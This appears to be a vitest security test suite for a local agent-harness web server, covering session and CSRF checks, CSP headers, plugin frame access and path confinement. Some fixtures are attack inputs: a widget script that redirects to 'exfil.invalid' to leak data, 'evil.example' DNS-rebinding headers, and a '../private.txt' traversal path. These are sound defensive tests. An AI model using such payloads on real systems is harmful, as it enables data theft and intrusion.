import { afterEach, expect, it, vi } from "vitest";
import { mkdtempSync, rmSync, mkdirSync, writeFileSync, truncateSync } from "node:fs";
import fs from "node:fs/promises";
import { syncBuiltinESMExports } from "node:module";
import { join, resolve } from "node:path";
import { tmpdir } from "node:os";
import { randomUUID } from "node:crypto";
import { buildWidgetServer, productionHtmlCsp } from "../apps/server/server.ts";
import { readArtifactAuthority, readArtifactVersionAuthority, readResourceGrantAuthority } from "../apps/server/server-durable-state.ts";
import { widgetDefinition } from "../packages/core/widgets.ts";
import { WIDGET_WORKER_CSP } from "../packages/widgets/protocol.ts";
import { serverTestApp } from './fixtures/server-test-app.ts';
import type {PluginRegistry} from '../packages/plugins/host.ts';
const cleanups:(()=>Promise<void>)[]=[];
afterEach(async()=>{for(const cleanup of cleanups.splice(0))await cleanup()});
async function setup(){
 return serverTestApp("harness-http-",{authenticate:false,removeRoot:true});
}
it('routes authenticated model discovery through thread scope and rejects malformed queries',async()=>{
 const {app,service}=await setup(),boot=await app.inject({url:'/api/bootstrap',headers:{host:'127.0.0.1:4317'}}),headers={host:'127.0.0.1:4317',cookie:String(boot.headers['set-cookie']).split(';')[0]},models=vi.spyOn(service,'models').mockResolvedValue([{id:'openai/scoped',provider:'openai',name:'Scoped'}]);
 const result=await app.inject({url:'/api/models?refresh=1&threadId=bound-thread',headers});expect(result.statusCode).toBe(200);expect(result.json().models[0].id).toBe('openai/scoped');expect(models).toHaveBeenCalledWith({refresh:true,threadId:'bound-thread'});
 for(const url of ['/api/models?threadId=','/api/models?threadId=a&threadId=b','/api/models?refresh=no'])expect((await app.inject({url,headers})).statusCode).toBe(400);
 expect((await app.inject({url:'/api/models?threadId=bound-thread',headers:{host:'127.0.0.1:4317'}})).statusCode).toBe(401);
});
it('reuses one serialized snapshot per committed sequence without bypassing authentication or invalidation',async()=>{
 const {app,store}=await setup(),boot=await app.inject({url:'/api/bootstrap',headers:{host:'127.0.0.1:4317'}}),headers={host:'127.0.0.1:4317',cookie:String(boot.headers['set-cookie']).split(';')[0]},snapshot=vi.spyOn(store,'snapshot');
 try {
  const first=await app.inject({url:'/api/snapshot',headers}),second=await app.inject({url:'/api/snapshot',headers});
  expect(first.statusCode).toBe(200);expect(first.headers['content-type']).toContain('application/json');expect(second.body).toBe(first.body);expect(snapshot).toHaveBeenCalledTimes(1);
  expect((await app.inject({url:'/api/snapshot',headers:{host:'127.0.0.1:4317'}})).statusCode).toBe(401);expect(snapshot).toHaveBeenCalledTimes(1);
  store.internal('fixture.change',null,()=>store.put('message','new',null,{id:'new',content:'Fresh committed data'}));
  const next=await app.inject({url:'/api/snapshot',headers});expect(next.json().messages).toEqual([{id:'new',content:'Fresh committed data'}]);expect(snapshot).toHaveBeenCalledTimes(2);
 } finally {snapshot.mockRestore();}
});
it('does not retain a serialized snapshot over the response-cache byte limit',async()=>{
 const {app,store}=await setup(),base=store.snapshot(),snapshot=vi.spyOn(store,'snapshot').mockReturnValue({...base,messages:[{id:'large',threadId:'thread',role:'assistant',content:'x'.repeat(16*1024*1024),runId:null,createdAt:''}]}),boot=await app.inject({url:'/api/bootstrap',headers:{host:'127.0.0.1:4317'}}),headers={host:'127.0.0.1:4317',cookie:String(boot.headers['set-cookie']).split(';')[0]};
 try {for(let n=0;n<2;n++)expect((await app.inject({url:'/api/snapshot',headers})).statusCode).toBe(200);expect(snapshot).toHaveBeenCalledTimes(2);} finally {snapshot.mockRestore();}
});
it("requires a browser session plus CSRF token for mutations",async()=>{
 const {app}=await setup();
 const denied=await app.inject({method:"POST",url:"/api/commands",headers:{host:"127.0.0.1:4317"},payload:{id:"a",type:"thread.create",payload:{}}});
 expect(denied.statusCode).toBe(401);
 const boot=await app.inject({method:"GET",url:"/api/bootstrap",headers:{host:"127.0.0.1:4317"}});
 const cookie=String(boot.headers["set-cookie"]).split(";")[0];const csrf=boot.json().csrfToken;
 const created=await app.inject({method:"POST",url:"/api/commands",headers:{host:"127.0.0.1:4317",cookie,"x-harness-csrf":csrf},payload:{id:"a",type:"thread.create",payload:{title:"Real thread"}}});
 expect(created.statusCode).toBe(200);expect(created.json().result.title).toBe("Real thread");
 const csrfDenied=await app.inject({method:"POST",url:"/api/commands",headers:{host:"127.0.0.1:4317",cookie},payload:{id:"b",type:"thread.create",payload:{}}});
 expect(csrfDenied.statusCode).toBe(403);
});
it('rejects a multibyte CSRF token as forbidden instead of failing the host',async()=>{
 const {app,store}=await setup(),boot=await app.inject({url:'/api/bootstrap',headers:{host:'127.0.0.1:4317'}}),cookie=String(boot.headers['set-cookie']).split(';')[0];
 const result=await app.inject({method:'POST',url:'/api/commands',headers:{host:'127.0.0.1:4317',cookie,'x-harness-csrf':String.fromCharCode(233).repeat(64)},payload:{id:'invalid-csrf',type:'thread.create',payload:{}}});
 expect(result.statusCode).toBe(403);expect(result.json().error.code).toBe('CSRF_REQUIRED');expect(store.all('thread')).toEqual([]);
});
it('requires a valid harness session for plugin frame, asset, and runtime routes',async()=>{
 const seen:string[]=[],registry={
  list:()=>[{id:'sample-plugin',name:'Sample',version:'1.0.0',apiVersion:1,compatibleGenVersions:'^0.6.3',frontendEntry:'frontend/index.html',hostEntry:'host/main.mjs'}],
  validateSurface:async()=>true,
  readAsset:async(_id:string,path:string)=>{seen.push(path);return {bytes:Buffer.from('<html><head></head><body>Private UI</body></html>'),contentType:'text/html'};},
  dispatch:async()=>null,
 } as unknown as PluginRegistry;
 const {app,host}=await serverTestApp('harness-http-plugin-',{authenticate:false,removeRoot:true,serverOptions:{plugins:registry}});
 for(const url of ['/plugins/sample-plugin/frame','/plugins/sample-plugin/frame?session=frame-session','/plugins/sample-plugin/app.js','/plugin-runtime/runtime.js']){
  const denied=await app.inject({url,headers:host});expect(denied.statusCode).toBe(401);expect(denied.body).not.toContain('Private UI');
 }
 expect(seen).toEqual([]);
 const boot=await app.inject({url:'/api/bootstrap',headers:host}),cookie=String(boot.headers['set-cookie']).split(';')[0],csrf=boot.json().csrfToken,authenticated={...host,cookie};
 const frame=await app.inject({url:'/plugins/sample-plugin/frame?session=frame-session',headers:authenticated});
 expect(frame.statusCode).toBe(200);expect(frame.headers['content-security-policy']).toContain('sandbox allow-scripts');expect(frame.headers['content-security-policy']).toContain("connect-src 'none'");expect(frame.body).toContain('Private UI');expect(seen).toEqual(['frontend/index.html']);
 const proof=/gen-plugin-bootstrap" content="([^"]+)"/.exec(frame.body)?.[1];expect(proof).toBeTruthy();
 expect((await app.inject({method:'POST',url:'/api/plugins/sample-plugin/frame-bootstrap',headers:{...authenticated,'x-harness-csrf':csrf},payload:{session:'frame-session',token:proof}})).statusCode).toBe(200);
 expect((await app.inject({method:'POST',url:'/api/plugins/sample-plugin/frame-bootstrap',headers:{...authenticated,'x-harness-csrf':csrf},payload:{session:'frame-session',token:proof}})).statusCode).toBe(403);
 expect((await app.inject({url:'/plugins/sample-plugin/frame',headers:{...host,cookie:'harness_session=0000000000000000000000000000000000000000000000000000000000000000'}})).statusCode).toBe(401);
 const originalOpen=fs.open,content=Buffer.from('trusted runtime'),fake={
  stat:async()=>({size:content.length,nlink:1,isFile:()=>true}),
  read:async(buffer:Buffer,offset:number,length:number,position:number)=>{
   if(position>=content.length)return{bytesRead:0,buffer};const count=Math.min(length,content.length-position);content.copy(buffer,offset,position,position+count);return{bytesRead:count,buffer};
  },
  close:async()=>{},
 },opened=vi.spyOn(fs,'open').mockImplementation((async(path:string)=>{
  if(String(path).replace(/\\/g,'/').endsWith('/dist/plugin-runtime/runtime.js'))return fake;
  return originalOpen(path,'r');
 }) as never);syncBuiltinESMExports();
 try{
  const runtime=await app.inject({url:'/plugin-runtime/runtime.js',headers:authenticated});
  expect(runtime.statusCode).toBe(200);expect(runtime.body).toBe('trusted runtime');
 }finally{opened.mockRestore();syncBuiltinESMExports();}
 vi.useFakeTimers({toFake:['Date']});
 try{
  vi.setSystemTime(Date.now()+24*60*60*1000+1);
  expect((await app.inject({url:'/plugins/sample-plugin/frame',headers:authenticated})).statusCode).toBe(401);
 }finally{vi.useRealTimers();}
});
it('bounds valid browser sessions and retains the most recently opened session',async()=>{
 const {app}=await setup(),headers={host:'127.0.0.1:4317'};let first='',last='';
 for(let n=0;n<1001;n++){const result=await app.inject({url:'/api/bootstrap',headers});last=String(result.headers['set-cookie']).split(';')[0];if(!n)first=last;}
 expect((await app.inject({url:'/api/snapshot',headers:{...headers,cookie:first}})).statusCode).toBe(401);
 expect((await app.inject({url:'/api/snapshot',headers:{...headers,cookie:last}})).statusCode).toBe(200);
});
it("rejects foreign origins and DNS rebinding hosts",async()=>{
 const {app}=await setup();
 expect((await app.inject({url:"/api/bootstrap",headers:{host:"evil.example:4317"}})).statusCode).toBe(403);
 expect((await app.inject({url:"/api/bootstrap",headers:{host:"127.0.0.1:4317",origin:"https://evil.example"}})).statusCode).toBe(403);
});
it('serves a complete deterministic production shell CSP without wildcard sources',async()=>{
 const registry={
  list:()=>[{id:'alpha-plugin',name:'Alpha',version:'1.0.0',apiVersion:1,compatibleGenVersions:'^0.6.3',frontendEntry:'frontend/index.html',hostEntry:'host/main.mjs'}],
  validateSurface:async()=>true,
  readAsset:async()=>({bytes:Buffer.from(''),contentType:'text/plain'}),
  dispatch:async()=>null,
 } as unknown as PluginRegistry;
 const {app}=await serverTestApp('harness-http-csp-',{authenticate:false,removeRoot:true,serverOptions:{dev:false,plugins:registry,widgetPort:4399}});
 const response=await app.inject({url:'/',headers:{host:'127.0.0.1:4317'}});
 expect([200,503]).toContain(response.statusCode);
 const expected=productionHtmlCsp('127.0.0.1:4317',['alpha-plugin'],4399);
 expect(response.headers['content-security-policy']).toBe(expected);expect(expected).not.toContain('*');
 const directives=Object.fromEntries(expected.split('; ').map(part=>{const split=part.indexOf(' ');return [part.slice(0,split),part.slice(split+1)];}));
 expect(directives).toEqual({
  'default-src':"'self'",
  'script-src':"'self'",
  'style-src':"'self' 'unsafe-inline'",
  'img-src':"'self' data: blob:",
  'connect-src':"'self'",
  'font-src':"'self' data:",
  'form-action':"'none'",
  'frame-ancestors':"'none'",
  'object-src':"'none'",
  'base-uri':"'self'",
  'frame-src':'http://127.0.0.1:4317/plugins/alpha-plugin/frame http://localhost:4399/widget/',
 });
 expect(directives['script-src']).not.toContain('unsafe-inline');expect(directives['script-src']).not.toContain('unsafe-eval');
 expect(productionHtmlCsp('localhost:4317',[],4399)).toContain('frame-src http://localhost:4399/widget/');
});
it("serves emitted module workers as JavaScript under nosniff",async()=>{
 const root=resolve('dist/web/assets');mkdirSync(root,{recursive:true});
 const name=`module-worker-${randomUUID()}.mjs`,path=join(root,name);writeFileSync(path,'export const worker=true;',{flag:'wx'});
 cleanups.push(async()=>{rmSync(path,{force:true})});
 const {app}=await serverTestApp("harness-http-",{authenticate:false,removeRoot:true,serverOptions:{dev:false}});const response=await app.inject({url:`/assets/${name}`,headers:{host:'127.0.0.1:4317'}});
 expect(response.statusCode).toBe(200);expect(response.headers['x-content-type-options']).toBe('nosniff');
 expect(response.headers['content-type']).toContain('text/javascript');expect(response.body).toContain('worker=true');
});
it("serves a selected file under a directory grant and denies paths outside it",async()=>{
 const {app,service,store}=await setup();
 const root=mkdtempSync(join(tmpdir(),"harness-export-"));cleanups.push(async()=>{rmSync(root,{recursive:true,force:true})});
 mkdirSync(join(root,"exports"));writeFileSync(join(root,"exports","draft.pdf"),"%PDF-1.7\nfixture");writeFileSync(join(root,"private.txt"),"outside");
 const thread=await service.command({id:"thread",type:"thread.create",payload:{}}) as {result:{id:string}};
 const grant=await service.command({id:"grant",type:"resource.grant",threadId:thread.result.id,payload:{path:join(root,"exports"),kind:"export"}}) as {result:{id:string}};
 const boot=await app.inject({url:"/api/bootstrap",headers:{host:"127.0.0.1:4317"}}),cookie=String(boot.headers["set-cookie"]).split(";")[0];
 const headers={host:"127.0.0.1:4317",cookie};
 const source=await app.inject({url:`/api/resources/${grant.result.id}/content?path=draft.pdf`,headers});
 expect(source.statusCode).toBe(200);expect(source.body).toBe("%PDF-1.7\nfixture");expect(source.headers["content-type"]).toContain("application/pdf");
 const denied=await app.inject({url:`/api/resources/${grant.result.id}/content?path=${encodeURIComponent("../private.txt")}`,headers});
 expect(denied.statusCode).toBe(403);expect(denied.body).not.toContain("outside");expect(store.snapshot().resources).toHaveLength(1);
});
it("rejects an oversized widget worker asset before serving it",async()=>{
 const {app}=await setup(),originalOpen=fs.open;
 const opened=vi.spyOn(fs,'open').mockImplementation((async(path:string)=>{
  if(String(path).replace(/\\/g,'/').endsWith('/dist/widget-runtime/worker.js'))return{
   stat:async()=>({size:8*1024*1024+1,nlink:1,isFile:()=>true}),
   read:async(buffer:Buffer)=>({bytesRead:0,buffer}),
   close:async()=>{},
  };
  return originalOpen(path,'r');
 }) as never);syncBuiltinESMExports();
 try{expect((await app.inject({url:'/widget-runtime/worker.js',headers:{host:'127.0.0.1:4317'}})).statusCode).toBe(503);}
 finally{opened.mockRestore();syncBuiltinESMExports();}
});
it("rejects an oversized static web asset before serving it",async()=>{
 const root=resolve('dist/web/assets');mkdirSync(root,{recursive:true});
 const name=`oversized-${randomUUID()}.js`,path=join(root,name);writeFileSync(path,'x',{flag:'wx'});truncateSync(path,32*1024*1024+1);
 cleanups.push(async()=>{rmSync(path,{force:true})});
 const {app}=await serverTestApp("harness-http-",{authenticate:false,removeRoot:true,serverOptions:{dev:false}});expect((await app.inject({url:`/assets/${name}`,headers:{host:'127.0.0.1:4317'}})).statusCode).toBe(503);
});
it("serves a credential-free worker asset with independent network and worker denial", async()=>{
 const {app}=await setup();
 const response=await app.inject({url:"/widget-runtime/worker.js",headers:{host:"127.0.0.1:4317"}});
 expect([200,503]).toContain(response.statusCode);
 expect(response.headers["content-security-policy"]).toBe(WIDGET_WORKER_CSP);
 expect(response.headers["x-content-type-options"]).toBe("nosniff");
 if(response.statusCode===200)expect(response.headers["content-type"]).toContain("text/javascript");
});
it("never embeds generated source in the trusted frame document",async()=>{
 const {service,store}=await setup();
 const widget=widgetDefinition({html:'<script>location="https://exfil.invalid/PRIVATE"</script>',inputSchema:{},eventSchema:{},stateSchema:{}});
 store.internal('fixture.widget',null,()=>store.put('artifactVersion','artifact@1','thread',{id:'artifact',threadId:'thread',widget}));
 const app=await buildWidgetServer(service,new Map([['mount',{artifactId:'artifact',revision:1,expiresAt:Date.now()+10_000}]]));cleanups.push(()=>app.close());
 const response=await app.inject({url:'/widget/artifact/1?ticket=mount',headers:{host:'127.0.0.1:4318'}}),document=response.body;
 expect(response.statusCode).toBe(200);expect(response.headers['content-security-policy']).toContain("default-src 'none'");
 expect(document).not.toContain("exfil.invalid");expect(document).not.toContain("PRIVATE");
 expect(document).toContain("Content-Security-Policy");
});
it('rejects repeated message-paging and search query parameters instead of failing the host',async()=>{
 const {app}=await setup(),boot=await app.inject({url:'/api/bootstrap',headers:{host:'127.0.0.1:4317'}}),headers={host:'127.0.0.1:4317',cookie:String(boot.headers['set-cookie']).split(';')[0]};
 for(const url of ['/api/threads/any/messages?beforeId=a&beforeId=b','/api/threads/any/messages?limit=5&limit=6','/api/threads/search?q=x&q=y','/api/threads/search?threads=a&threads=b'])expect((await app.inject({url,headers})).statusCode).toBe(400);
 const omitted=await app.inject({url:'/api/threads/search?q=needle',headers});
 expect(omitted.statusCode).toBe(400);expect(omitted.json().error.code).toBe('INVALID_INPUT');
});
it('keeps archived threads out of deep message search like every other thread read',async()=>{
 const {app,store}=await setup(),boot=await app.inject({url:'/api/bootstrap',headers:{host:'127.0.0.1:4317'}}),headers={host:'127.0.0.1:4317',cookie:String(boot.headers['set-cookie']).split(';')[0]};
 store.internal('fixture.change',null,()=>{
  for(const id of ['live','archived']){
   store.put('thread',id,id,{id,title:id,status:'completed',kind:'chat',createdAt:'',updatedAt:''});
   store.put('message',`${id}-message`,id,{id:`${id}-message`,threadId:id,role:'user',content:'the needle is here',createdAt:'',runId:null});
  }
  store.put('archivedThread','archived','archived',true);
 });
 const found=await app.inject({url:'/api/threads/search?q=needle&threads=live,archived',headers});
 expect(found.statusCode).toBe(200);expect(found.json().threadIds).toEqual(['live']);
});
it('deduplicates explicit deep-search scope and ignores malformed ids before scanning',async()=>{
 const {app,store}=await setup(),boot=await app.inject({url:'/api/bootstrap',headers:{host:'127.0.0.1:4317'}}),headers={host:'127.0.0.1:4317',cookie:String(boot.headers['set-cookie']).split(';')[0]};
 store.internal('fixture.deep-search-scope',null,()=>{
  store.put('thread','live','live',{id:'live',title:'live',status:'completed',kind:'chat',createdAt:'',updatedAt:''});
  store.put('message','live-message','live',{id:'live-message',threadId:'live',role:'user',content:'the needle is here',createdAt:'',runId:null});
 });
 const found=await app.inject({url:'/api/threads/search?q=needle&threads=live,live,bad%20id,..%2Foutside',headers});
 expect(found.statusCode).toBe(200);expect(found.json().threadIds).toEqual(['live']);
 const malformedOnly=await app.inject({url:'/api/threads/search?q=needle&threads=bad%20id,..%2Foutside',headers});
 expect(malformedOnly.statusCode).toBe(200);expect(malformedOnly.json().threadIds).toEqual([]);
});
it('rejects a malformed message limit instead of returning a smaller page', async () => {
 const {app,store}=await setup(),host='127.0.0.1:4317',boot=await app.inject({url:'/api/bootstrap',headers:{host}}),headers={host,cookie:String(boot.headers['set-cookie']).split(';')[0]};
 store.internal('fixture.thread','paging',()=>store.put('thread','paging','paging',{id:'paging',kind:'chat',title:'Paging'}));
 const endpoint='/api/threads/paging/messages';
 for(const limit of ['2.5','2oops','2e1']){
  const response=await app.inject({url:endpoint+'?limit='+limit,headers});
  expect(response.statusCode).toBe(400);expect(response.json().error.code).toBe('INVALID_INPUT');
 }
 for(const suffix of ['', '?limit=02'])expect((await app.inject({url:endpoint+suffix,headers})).statusCode).toBe(200);
});

it('fails closed when artifact authority custody contradicts the durable body',async()=>{
 const {store}=await setup(),invalid=expect.objectContaining({code:'SERVER_STORE_INVALID'});
 store.internal('fixture.artifact-custody',null,()=>{
  store.put('artifact','cross-custody','attacker',{id:'cross-custody',threadId:'victim',revision:1});
  store.put('artifact','missing-thread','thread',{id:'missing-thread',revision:1});
  store.put('artifactVersion','cross-custody@1','attacker',{id:'cross-custody',threadId:'victim'});
 });
 expect(()=>readArtifactAuthority(store,'cross-custody')).toThrow(invalid);
 expect(()=>readArtifactAuthority(store,'missing-thread')).toThrow(invalid);
 expect(()=>readArtifactVersionAuthority(store,'cross-custody',1)).toThrow(invalid);
 store.internal('fixture.artifact-valid',null,()=>{
  store.put('artifact','exact','thread',{id:'exact',threadId:'thread',revision:1});
  store.put('artifactVersion','exact@1','thread',{id:'exact',threadId:'thread'});
 });
 expect(readArtifactAuthority(store,'exact')).toMatchObject({id:'exact',threadId:'thread'});
 expect(readArtifactVersionAuthority(store,'exact',1)).toMatchObject({id:'exact',threadId:'thread'});
});

it('admits canonical generated-image provenance on resource grant authority',async()=>{
 const {store}=await setup(),invalid=expect.objectContaining({code:'SERVER_STORE_INVALID'});
 const provenance={kind:'generated-image',model:'gpt-image-2',promptSha256:'a'.repeat(64),generationId:'gen-1',index:0,size:'1024x1024',quality:'high',background:'auto',referenceIds:[]};
 const resource={id:'generated',threadId:'thread',kind:'attachment',path:'/tmp/generated.png',label:'generated.png',writable:false,createdAt:'2026-01-01T00:00:00.000Z',provenance};
 store.internal('fixture.generated-resource','thread',()=>store.put('resource','generated','thread',resource));
 expect(readResourceGrantAuthority(store,'generated')).toMatchObject({id:'generated',provenance});
 store.internal('fixture.bad-generated-resource','thread',()=>store.put('resource','bad-generated','thread',{...resource,id:'bad-generated',provenance:{...provenance,kind:'user-upload'}}));
 expect(()=>readResourceGrantAuthority(store,'bad-generated')).toThrow(invalid);
});

it('fails closed on malformed durable route authority before thread or resource reads',async()=>{
 const {app,service,store}=await setup();
 const thread=await service.command({id:'thread-authority',type:'thread.create',payload:{}}) as {result:{id:string}};
 const boot=await app.inject({url:'/api/bootstrap',headers:{host:'127.0.0.1:4317'}}),headers={host:'127.0.0.1:4317',cookie:String(boot.headers['set-cookie']).split(';')[0]};
 const valid=store.get<Record<string,unknown>>('thread',thread.result.id)!;
 store.internal('fixture.corrupt-thread',thread.result.id,()=>store.put('thread',thread.result.id,thread.result.id,{...valid,id:'different-thread'}));
 const messages=await app.inject({url:`/api/threads/${thread.result.id}/messages`,headers});
 expect(messages.json().error.code).toBe('SERVER_STORE_INVALID');

 const x=await setup(),created=await x.service.command({id:'thread-resource',type:'thread.create',payload:{}}) as {result:{id:string}};
 const grant=await x.service.command({id:'grant-resource',type:'resource.grant',threadId:created.result.id,payload:{path:tmpdir(),kind:'export'}}) as {result:{id:string}};
 const xboot=await x.app.inject({url:'/api/bootstrap',headers:{host:'127.0.0.1:4317'}}),xheaders={host:'127.0.0.1:4317',cookie:String(xboot.headers['set-cookie']).split(';')[0]};
 const row=x.store.get<Record<string,unknown>>('resource',grant.result.id)!;
 x.store.internal('fixture.corrupt-resource',created.result.id,()=>x.store.put('resource',grant.result.id,created.result.id,{...row,writable:'yes'}));
 const content=await x.app.inject({url:`/api/resources/${grant.result.id}/content`,headers:xheaders});
 expect(content.json().error.code).toBe('SERVER_STORE_INVALID');
});
